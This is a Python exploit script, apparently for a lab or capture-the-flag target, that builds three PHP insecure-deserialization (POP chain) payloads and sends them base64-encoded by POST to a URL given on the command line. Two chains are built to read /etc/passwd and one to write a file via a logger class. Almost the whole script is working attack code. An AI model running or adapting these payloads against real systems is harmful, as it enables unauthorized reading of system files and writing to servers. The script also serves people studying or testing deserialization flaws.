#!/usr/bin/env python3
# Test with real POP chain payloads

import requests
import sys
import base64

def create_user_payload():
    """Create User -> FileHandler chain payload"""
    # User::__destruct() -> User::cleanup() -> FileHandler::read() -> file_get_contents()
    payload = 'O:4:"User":1:{s:6:"handler";O:11:"FileHandler":1:{s:4:"file";s:11:"/etc/passwd";}}'
    return payload

def create_config_payload():
    """Create Config -> Logger chain payload"""
    # Config::__wakeup() -> Config::init() -> Logger::write() -> file_put_contents()
    payload = 'O:6:"Config":1:{s:6:"logger";O:6:"Logger":2:{s:4:"path";s:8:"test.txt";s:4:"data";s:4:"test";}}'
    return payload

def create_cache_payload():
    """Create Cache -> Database chain payload"""
    # Cache::__toString() -> Cache::get() -> Database::query() -> file_get_contents()
    payload = 'O:5:"Cache":1:{s:2:"db";O:8:"Database":1:{s:4:"file";s:11:"/etc/passwd";}}'
    return payload

if __name__ == '__main__':
    if len(sys.argv) < 2:
        print("[#] Usage: python test_real_payload.py [URL] [chain_type]")
        print("[#]   chain_type: user, config, cache (default: user)")
        sys.exit(1)
    
    BASEURL = sys.argv[1]
    chain_type = sys.argv[2] if len(sys.argv) > 2 else "user"
    
    if chain_type == "user":
        payload = create_user_payload()
        print("[#] Testing User -> FileHandler chain")
    elif chain_type == "config":
        payload = create_config_payload()
        print("[#] Testing Config -> Logger chain")
    elif chain_type == "cache":
        payload = create_cache_payload()
        print("[#] Testing Cache -> Database chain")
    else:
        print("[!] Invalid chain_type. Use: user, config, cache")
        sys.exit(1)
    
    payload_b64 = base64.b64encode(payload.encode("ascii")).decode("ascii")
    
    print("[#] Payload (raw): {}".format(payload))
    print("[#] Payload (base64): {}".format(payload_b64))
    print("[#] Sending POST request...")
    
    try:
        response = requests.post(BASEURL, data={"data": payload_b64}, timeout=10)
        print("[+] Status code: {}".format(response.status_code))
        print("[+] Response: {}".format(response.text[:200]))
    except Exception as e:
        print("[!] Error: {}".format(str(e)))

